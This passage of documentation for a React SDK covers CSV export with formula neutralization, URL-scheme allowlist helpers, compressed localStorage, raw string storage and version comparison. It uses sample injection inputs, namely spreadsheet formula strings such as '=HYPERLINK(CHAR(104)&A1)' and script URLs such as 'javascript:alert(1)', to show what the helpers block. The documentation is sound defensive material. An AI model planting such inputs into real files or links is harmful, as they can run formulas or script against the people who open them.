| TAB + `=1+1` | text | text `'` + TAB + `=1+1` (measured before #481; today the field is also quoted, see below) |
| space + `=1+1` | text | text (not a trigger) |
| `\n=1+1` (quoted field) | text | text (not a trigger) |

LibreOffice only evaluated `=`. `+`, `@` and TAB stay in the trigger because Excel and Google Sheets read them as the start of a formula — that is OWASP's list, and it was not measured in Excel here.

!!! tip "`;` is the right delimiter in a pt-BR locale"
    Where the decimal separator is the comma, Excel opens a comma-separated CSV **in a single column**. `{ delimiter: ";" }` fixes it — and the escaping follows, quoting the field that contains `;`.

!!! check "Text holding the other locale's separator is quoted"
    The same file is routinely opened by spreadsheets with different separators: in a `,` CSV, a pt-BR Excel may split the line on `;`. So text holding `,`, `;` or TAB is **always** quoted, whatever the delimiter. A quoted field is not split by the spreadsheet, so the segment after the separator never starts a cell — and the user's text goes out intact, with no `'` mid-text. With the default delimiter:

    | Input | Before (up to 0.77) | Now |
    | --- | --- | --- |
    | `x;=HYPERLINK(CHAR(104)&A1)` | `x;=HYPERLINK(CHAR(104)&A1)` | `"x;=HYPERLINK(CHAR(104)&A1)"` |
    | `a,=1+2` (with `delimiter: ";"`) | `a,=1+2` | `"a,=1+2"` |
    | `x` + TAB + `=1+2` | `x` + TAB + `=1+2` | `"x` + TAB + `=1+2"` |
    | TAB + `=1+1` | `'` + TAB + `=1+1` | `"'` + TAB + `=1+1"` (a single prefix, at the start) |
    | `-1.234,56` (with `delimiter: ";"`) | `-1.234,56` | `-1.234,56` (plain number: not quoted) |

    The `'` still goes only at the start of the field, as before. Output measured with `toCsv` on both versions; no spreadsheet was available in the environment, so **how** Excel and LibreOffice read these files was not measured. `{ neutralizeFormulas: false }` turns this off too and keeps quoting by the delimiter only.

!!! info "`0` and `false` are exported; `null` and `undefined` become empty fields"
    Empty means absent, not falsy. Treating `0` as empty is how a report starts under-reporting every row that legitimately holds a zero. A `Date` is written as ISO, which any system re-imports without guessing a format.

!!! note "An empty list still writes the header, not an empty file"
    Whoever opens it needs to see which columns they asked for. A zero-byte file looks like a failed export.

---

## A URL that came from someone else — `safeLinkUrl`, `safeImageUrl`, `safeAttachmentUrl`

Every `href` built from user data is a place where `javascript:alert(1)` becomes script on click. React 19 swaps a `javascript:` `href` for a stub that throws, but the SDK accepts React 18 — and 18 only warns in the console. Measured with `react-dom` 18.3.1: the `href` is written verbatim, and clicking it runs the script in Chromium 153 and Firefox 155, **even with `download`** on the `<a>`.

The three helpers are the same scheme allowlist that `Markdown` and `Chat` use internally. They return the URL, or `null` when it must not become an `href`/`src`:

```tsx
import { safeAttachmentUrl, safeImageUrl, safeLinkUrl } from "tempest-react-sdk";

export function Attachment({ url, name }: { url: string; name: string }) {
  const href = safeAttachmentUrl(url);
  return href ? (
    <a href={href} download={name}>
      {name}
    </a>
  ) : (
    <span>{name}</span>
  );
}

safeLinkUrl("https://x.dev"); // "https://x.dev"
safeLinkUrl("JaVaScRiPt:alert(1)"); // null
safeImageUrl("data:image/svg+xml;base64,PHN2Zz4="); // null
```

| Helper | Accepts | Use for |
| --- | --- | --- |
| `safeLinkUrl` | `http`, `https`, `mailto`, `tel`, `sms`, relative | a link the person clicks |
| `safeImageUrl` | the same + raster `data:image/` (png/jpeg/gif/webp/avif/bmp) | an image `src` |
| `safeAttachmentUrl` | `http`, `https`, `blob`, relative + raster `data:image/` | a file to download — `blob:` is the upload still in flight |

!!! check "Allowlist, not blocklist"
    Before comparing, all three strip whitespace and control characters, so `java\tscript:` and `\u0001javascript:` fall as `javascript:`. A blocklist would have to enumerate every spelling; the allowlist refuses what it does not know.

!!! info "`safeAttachmentUrl` returns the URL as given"
    The scheme is judged on the normalized form, but the original comes back: normalizing deletes spaces, and `/files/final report.pdf` is a real path. Normalization only **removes** characters — more than the browser's URL parser removes — so there is no scheme the browser sees that the helper does not.

## Compressed storage — `compressedStorage`

`localStorage` gives you roughly **5 MB per origin** and bills **two bytes per character**. An offline-first app that stores real state — a game save, a long draft, a catalogue cache — hits that ceiling sooner than you would guess, and the symptom is a `QuotaExceededError` in the middle of a write, not a warning.

`compressedStorage` is the same typed wrapper as `storage`, except it gzips what it writes:

```ts
import { compressedStorage } from "tempest-react-sdk";

compressedStorage.set("save", { level: 12, inventory: items });

const save = compressedStorage.get("save", null);
```

- `get<T>(key, fallback)` — decompresses and parses. A missing, unreadable or corrupt key returns `fallback`; it never throws.
- `set<T>(key, value)` — compresses and writes.
- `remove(key)` — deletes the key.

!!! tip "Both are the same implementation, through `createJsonStorage`"
    `storage` and `compressedStorage` are the **same** function underneath —
    `createJsonStorage(codec)` — so their surfaces cannot drift. Through v0.44.0
    the compressed one was a hand-written copy of the same guards and had **no
    `remove`**, while its own docstring promised the two were interchangeable at
    the call site. Anybody who followed that promise broke on the first `remove`.

    A custom codec takes the same path:

    ```ts
    import { createJsonStorage } from "tempest-react-sdk";

    // A store that encrypts before writing.
    const secrets = createJsonStorage({
      serialize: (value) => encrypt(JSON.stringify(value)),
      deserialize: (raw) => JSON.parse(decrypt(raw)),
    });
    ```

    If the codec **throws**, the value is written as plain JSON rather than
    dropped: a larger record still loads, an absent one does not. Only a value not
    even JSON can represent (a cycle) loses the write.

!!! check "Reads are capped at 64 MiB decompressed"
    Deflate reaches ~1000:1 on repetitive data (measured with fflate: 20 MB of `"A"` become 19 551 bytes), so the ~5 MB of an origin's `localStorage` could ask for gigabytes on read. `decompressFromString` reads the size the gzip trailer declares and refuses anything above 64 MiB **before** allocating — fflate never exceeds the declared size, so the bound holds even when the trailer lies. A corrupted value fails fast instead of freezing the tab; `compressedStorage` returns the fallback, as with any failed read.

### The format is self-describing

Every value written carries a `~tgz1:` prefix. That solves the annoying part of turning compression on for a key that already exists: a read without the marker falls through to a plain `JSON.parse`, so **data already stored stays readable**. No migration, no orphaned save.

The same path covers a degraded write: if compression fails, the value is stored as plain JSON rather than dropped — a bigger record still loads, an absent one does not.

!!! note "Why base64 rather than packing into UTF-16"
    Base64 costs a third more characters than the raw compressed bytes, and `localStorage` still bills two bytes per character on top of that. Packing the bytes straight into UTF-16 code units would be denser, but lone surrogates survive neither every storage implementation nor a JSON round-trip — and a save that decodes to garbage is far worse than one that is bigger. Even with that slack, a typical JSON document lands well under a third of its original size.

### With `useLocalStorage`

For React state, pass the codec instead of using the imperative API — you get the hook's cross-tab sync and SSR guard for free:

```ts
import { compressedStorageCodec, useLocalStorage } from "tempest-react-sdk";

const [save, setSave] = useLocalStorage("save", EMPTY_SAVE, compressedStorageCodec);
```

`compressToString` / `decompressFromString` are exported standalone too, for when the destination is not `localStorage` (a backup `POST`, an `IndexedDB` record).

!!! warning "Not for everything"
    Compression costs CPU on both ends. For a theme preference or a boolean flag, use plain `storage` — the gain is zero and the cost is not. `compressedStorage` starts paying off at payloads in the tens of KB.

## Raw strings — `getRaw` and `setRaw`

`get`/`set` run the codec **both ways**: `storage.set("theme", "dark")` stores `"dark"` — with the quotes. That is correct while the key is yours, and a silent problem the day it is not:

```ts
import { storage } from "tempest-react-sdk";

localStorage.setItem("theme", "dark"); // what the app already had, or another library

storage.get("theme", "system"); // "system" — JSON.parse threw and it fell back
storage.getRaw("theme"); // "dark"

storage.setRaw("theme", "dark"); // stores dark, unquoted — the old reader keeps working
```

- `getRaw(key)` — returns the string exactly as stored, or `null` (absent key, storage unavailable).
- `setRaw(key, value)` — stores the string exactly as given.

Same best-effort policy as the JSON pair: SSR-safe, never throws, swallows quota and private-mode errors.

!!! danger "Adopting `storage` on a key that already exists is a migration, not an import change"
    Without the raw pair, swapping `localStorage.getItem` for `storage.get` does two things at once: reading the old value lands in the `catch` and returns the fallback, and the first write replaces the value with a quoted one the old code no longer recognises. **Nothing fails visibly.** In an installed PWA that is the user's preference reset; when the key holds a refresh token, it is a logout.

    Use `getRaw`/`setRaw` on the existing key, or migrate it on purpose — read with `getRaw`, write back with `set`.

!!! tip "Interop with whatever does not speak JSON"
    The `ThemeProvider`'s `tempest-theme` key is the example inside the SDK itself: it holds a bare `dark`, because the inline script from `themeInitScript()` reads it before any of the app's JavaScript runs. Since v0.65.0 `ThemeProvider` uses `storage.getRaw`/`setRaw`, so the SDK has a single path to `localStorage` — and the key stays readable by whoever reads it by hand.

!!! note "It applies to a store with a codec too"
    `getRaw` on `compressedStorage` returns the compressed string with its `~tgz1:` marker, undecompressed: raw means *without the codec*, not *without compression specifically*.

---

## Versions — `compareVersions`

Compares two `x.y.z` versions and returns `-1` (older), `0` (equal) or `1`
(newer). It is the check that decides when to show
[`ForceUpdatePage`](./components/status-pages.md#forceupdatepage-and-compareversions):

```ts
import { compareVersions } from "tempest-react-sdk";

compareVersions("1.10.0", "1.9.9"); // 1 — compares numbers, not text
compareVersions("1.2", "1.2.0"); // 0 — a missing segment counts as 0
compareVersions("2.0.0-beta.1", "2.0.0"); // 0 — a -…/+… suffix is ignored, as in the native SDK
```

---

## Recap

- Import any helper straight from `tempest-react-sdk` — they are all named, pure, tree-shakable exports.
- **Spreadsheets**: `writeXlsx(headers, rows)` builds a single-sheet UTF-8 `.xlsx` as a `Uint8Array` (no CSV BOM drama).
- **ZIP**: `createZip(entries, { onProgress })` packs spreadsheet + photos in ~8 ms slices without freezing the screen, and stores already-compressed files instead of recompressing them.
- **CSV**: `toCsv(rows, columns)` writes the file with RFC 4180 escaping and a BOM, and neutralizes formulas by default; `downloadCsv(...)` hands it straight to the user.
- **User URLs**: `safeLinkUrl`, `safeImageUrl` and `safeAttachmentUrl` return the URL or `null` — a scheme allowlist before any `href`/`src`.
- **Dates and percentages**: `formatDate("2026-11-16")` shows the 16th in every time zone and `formatTime` gives `HH:mm` from an instant or a `time` column; `formatDateForInput` gives the `yyyy-MM-dd` an `<input type="date">` insists on and `formatDateTimeForInput` gives the `yyyy-MM-ddTHH:mm` an `<input type="datetime-local">` wants (both from local parts, without the UTC shift); `percentOf` returns `0` instead of `NaN` when the base is zero; `formatPercent(v, { mode: "truncate" })` cuts without floating-point error; `relativeDayLabel` gives "Hoje"/"Ontem"/the date by local calendar day.
- **Compressed storage**: `compressedStorage.get/set` gzips what it writes; the self-describing format (`~tgz1:`) reads older values with no migration. In React, `useLocalStorage(key, def, compressedStorageCodec)`.
- **Arrays/Objects**: `groupBy`, `uniqueBy`, `chunk`, `range`, `pick`, `omit`, `deepMerge`, `isEmpty` — always immutable; `deepMerge` replaces arrays instead of merging them.
- **Guards**: `isDefined`, `isString`, `isNumber`, `isPlainObject`, `assertNever` — safe narrowing + `switch` exhaustiveness.
- **Functions**: `debounce`/`throttle` (with `.cancel()`), `once`, `memoizeOne` to control execution.
- **Promises/IDs/Strings/Numbers**: `sleep`, `withTimeout`, `randomId`, `capitalize`/`camelCase`/`kebabCase`/`pluralize`, `formatBytes`/`formatCompactNumber`.

## See also

- [Utility hooks](./hooks.md) — `useDebounce` is the React flavor of `debounce`.
- [Utility & headless](./components/utility.md) — components that wrap some of these helpers (`Money`, `RelativeTime`).
